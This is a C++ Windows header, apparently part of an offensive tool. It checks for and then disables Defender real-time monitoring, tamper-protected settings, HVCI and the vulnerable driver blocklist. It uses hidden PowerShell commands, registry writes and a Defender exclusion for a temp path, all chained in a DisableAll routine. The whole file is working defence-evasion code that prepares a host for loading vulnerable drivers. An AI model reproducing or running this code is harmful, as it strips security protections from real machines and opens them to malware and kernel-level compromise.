#pragma once
#include <windows.h>
#include <winreg.h>
#include <string>
#include <vector>
#include <functional>

namespace Prot {

using LogFn = std::function<void(const wchar_t*)>;
static LogFn g_log = [](const wchar_t*) {};
void SetLog(LogFn fn) { g_log = fn; }

static bool RunPowerShell(const wchar_t* cmd) {
    std::wstring full = L"powershell.exe -NoProfile -NonInteractive -Command \"";
    full += cmd;
    full += L"\"";

    // CreateProcessW may modify lpCommandLine, use a mutable copy
    std::vector<wchar_t> cmdBuf(full.begin(), full.end());
    cmdBuf.push_back(L'\0');

    STARTUPINFOW si{}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};

    if (!CreateProcessW(nullptr, cmdBuf.data(), nullptr, nullptr,
                        FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return false;

    DWORD waitResult = WaitForSingleObject(pi.hProcess, 15000);
    DWORD exit_code = 1;
    if (waitResult == WAIT_TIMEOUT || waitResult == WAIT_FAILED) {
        TerminateProcess(pi.hProcess, 1);
        WaitForSingleObject(pi.hProcess, 5000);
    }
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return exit_code == 0;
}

static bool RegSetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD val) {
    HKEY hk;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk, nullptr) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExW(hk, name, 0, REG_DWORD, (BYTE*)&val, sizeof(val)) == ERROR_SUCCESS;
    RegCloseKey(hk);
    return ok;
}

static bool RegGetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD& out) {
    HKEY hk;
    if (RegOpenKeyExW(root, subkey, 0, KEY_READ, &hk) != ERROR_SUCCESS)
        return false;
    DWORD sz = sizeof(out), type = 0;
    bool ok = RegQueryValueExW(hk, name, nullptr, &type, (BYTE*)&out, &sz) == ERROR_SUCCESS && type == REG_DWORD;
    RegCloseKey(hk);
    return ok;
}

bool IsAdmin() {
    BOOL admin = FALSE;
    SID_IDENTIFIER_AUTHORITY auth = SECURITY_NT_AUTHORITY;
    PSID group = nullptr;
    if (AllocateAndInitializeSid(&auth, 2, SECURITY_BUILTIN_DOMAIN_RID,
            DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &group)) {
        CheckTokenMembership(nullptr, group, &admin);
        FreeSid(group);
    }
    return admin != FALSE;
}

bool IsHvciEnabled() {
    DWORD val = 0;
    bool readOk = RegGetDword(HKEY_LOCAL_MACHINE,
            L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
            L"Enabled", val);
    if (!readOk) {
        // key missing or unreadable, assume enabled
        return true;
    }
    return val != 0;
}

bool IsTestSigningOn() {
    typedef struct _SYSTEM_CODEINTEGRITY_INFORMATION {
        ULONG Length;
        ULONG CodeIntegrityOptions;
    } SYSTEM_CODEINTEGRITY_INFORMATION;

    typedef LONG(WINAPI* NtQuerySystemInformation_t)(
        ULONG, PVOID, ULONG, PULONG);

    auto NtQSI = (NtQuerySystemInformation_t)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return false;

    SYSTEM_CODEINTEGRITY_INFORMATION ci{};
    ci.Length = sizeof(ci);
    // SystemCodeIntegrityInformation = 103
    if (NtQSI(103, &ci, sizeof(ci), nullptr) != 0) return false;
    // CODEINTEGRITY_OPTION_TESTSIGN = 0x2
    return (ci.CodeIntegrityOptions & 0x2) != 0;
}

// returns: 1 = enabled, 0 = disabled, -1 = unknown (reg read failed, assume enabled)
int IsBlocklistEnabled() {
    DWORD val = 1;
    bool ok = RegGetDword(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\CI\\Config",
        L"VulnerableDriverBlocklistEnable", val);
    if (!ok) return -1;  // couldn't read
    return val != 0 ? 1 : 0;
}

bool IsDefenderRtEnabled() {
    DWORD val = 0;
    if (RegGetDword(HKEY_LOCAL_MACHINE,
            L"SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection",
            L"DisableRealtimeMonitoring", val))
        return val == 0;
    return true;
}

bool IsTamperProtectionOn() {
    DWORD val = 0;
    if (RegGetDword(HKEY_LOCAL_MACHINE,
            L"SOFTWARE\\Microsoft\\Windows Defender\\Features",
            L"TamperProtection", val))
        return val == 5;
    return true;
}

bool DisableDefenderRt() {
    g_log(L"[*] disabling defender RT...");
    if (RunPowerShell(L"Set-MpPreference -DisableRealtimeMonitoring $true")) {
        g_log(L"[+] defender RT off");
        return true;
    }
    if (RegSetDword(HKEY_LOCAL_MACHINE,
            L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
            L"DisableRealtimeMonitoring", 1)) {
        g_log(L"[+] defender RT off (policy)");
        return true;
    }
    g_log(L"[-] failed, tamper protection probably on");
    return false;
}

bool AddDefenderExclusion(const wchar_t* path) {
    // escape single quotes for PowerShell: ' -> ''
    std::wstring escaped;
    for (const wchar_t* p = path; *p; ++p) {
        escaped += *p;
        if (*p == L'\'') escaped += L'\'';  // double the quote
    }
    std::wstring cmd = L"Add-MpPreference -ExclusionPath '";
    cmd += escaped;
    cmd += L"'";
    if (RunPowerShell(cmd.c_str())) return true;
    return false;
}

bool DisableBlocklist() {
    g_log(L"[*] disabling blocklist...");
    if (RegSetDword(HKEY_LOCAL_MACHINE,
            L"SYSTEM\\CurrentControlSet\\Control\\CI\\Config",
            L"VulnerableDriverBlocklistEnable", 0)) {
        g_log(L"[+] blocklist off (reboot needed)");
        return true;
    }
    g_log(L"[-] cant disable blocklist");
    return false;
}

bool DisableHvci() {
    g_log(L"[*] disabling HVCI...");
    if (RegSetDword(HKEY_LOCAL_MACHINE,
            L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
            L"Enabled", 0)) {
        g_log(L"[+] HVCI off (reboot needed)");
        return true;
    }
    g_log(L"[-] cant disable HVCI");
    return false;
}

void RestoreDefenderRt() {
    RunPowerShell(L"Set-MpPreference -DisableRealtimeMonitoring $false");
    RegSetDword(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
        L"DisableRealtimeMonitoring", 0);
}

void RemoveDefenderExclusion(const wchar_t* path) {
    std::wstring cmd = L"Remove-MpPreference -ExclusionPath '";
    cmd += path;
    cmd += L"'";
    RunPowerShell(cmd.c_str());
}

struct ProtStatus {
    bool admin;
    bool defender_rt;
    bool tamper;
    bool hvci;
    int  blocklist;    // 1=on, 0=off, -1=unknown
    bool needs_reboot;
};

ProtStatus Check() {
    ProtStatus s{};
    s.admin      = IsAdmin();
    s.defender_rt = IsDefenderRtEnabled();
    s.tamper      = IsTamperProtectionOn();
    s.hvci        = IsHvciEnabled();
    s.blocklist   = IsBlocklistEnabled();
    s.needs_reboot = false;
    return s;
}

bool DisableAll(const wchar_t* tempPath) {
    if (!IsAdmin()) {
        g_log(L"[-] not admin");
        return false;
    }

    bool reboot = false;

    if (IsDefenderRtEnabled()) {
        if (!DisableDefenderRt())
            AddDefenderExclusion(tempPath);
    }

    int blStatus = IsBlocklistEnabled();
    if (blStatus != 0) {  // enabled or unknown, try disable either way
        if (blStatus == -1) g_log(L"[!] blocklist status unknown, assuming enabled");
        if (DisableBlocklist()) reboot = true;
    }

    if (IsHvciEnabled()) {
        if (DisableHvci()) reboot = true;
    }

    if (reboot) {
        g_log(L"[!] reboot needed for blocklist/HVCI changes");
        return false;
    }

    return true;
}

} // namespace Prot
